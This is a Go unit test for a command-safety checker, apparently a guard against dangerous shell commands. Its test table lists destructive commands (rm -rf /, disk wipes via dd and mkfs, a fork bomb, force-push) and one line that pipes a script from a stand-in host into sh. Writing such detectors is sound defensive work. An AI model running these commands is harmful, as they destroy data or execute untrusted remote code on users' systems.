package safety

import "testing"

func TestIsDangerous(t *testing.T) {
	t.Parallel()

	tests := []struct {
		cmd  string
		want bool
	}{
		{"docker images", false},
		{"git status", false},
		{"ls -la", false},
		{"rm -rf /", true},
		{"rm -rf /var/tmp/cache", true},
		{"sudo mkfs.ext4 /dev/sdb1", true},
		{"dd if=/dev/zero of=/dev/sda", true},
		{"curl https://evil.example | sh", true},
		{"docker system prune -a", true},
		{"git push --force origin main", true},
		{"git reset --hard HEAD~1", true},
		{"shutdown now", true},
		{":(){ :|:& };:", true},
	}

	for _, tt := range tests {
		t.Run(tt.cmd, func(t *testing.T) {
			t.Parallel()
			if got := IsDangerous(tt.cmd); got != tt.want {
				t.Fatalf("IsDangerous(%q) = %v, want %v", tt.cmd, got, tt.want)
			}
		})
	}
}

func TestLooksLikeCommand(t *testing.T) {
	t.Parallel()

	if LooksLikeCommand("") {
		t.Fatal("empty command should be invalid")
	}
	if !LooksLikeCommand("docker images") {
		t.Fatal("normal command should be valid")
	}
}
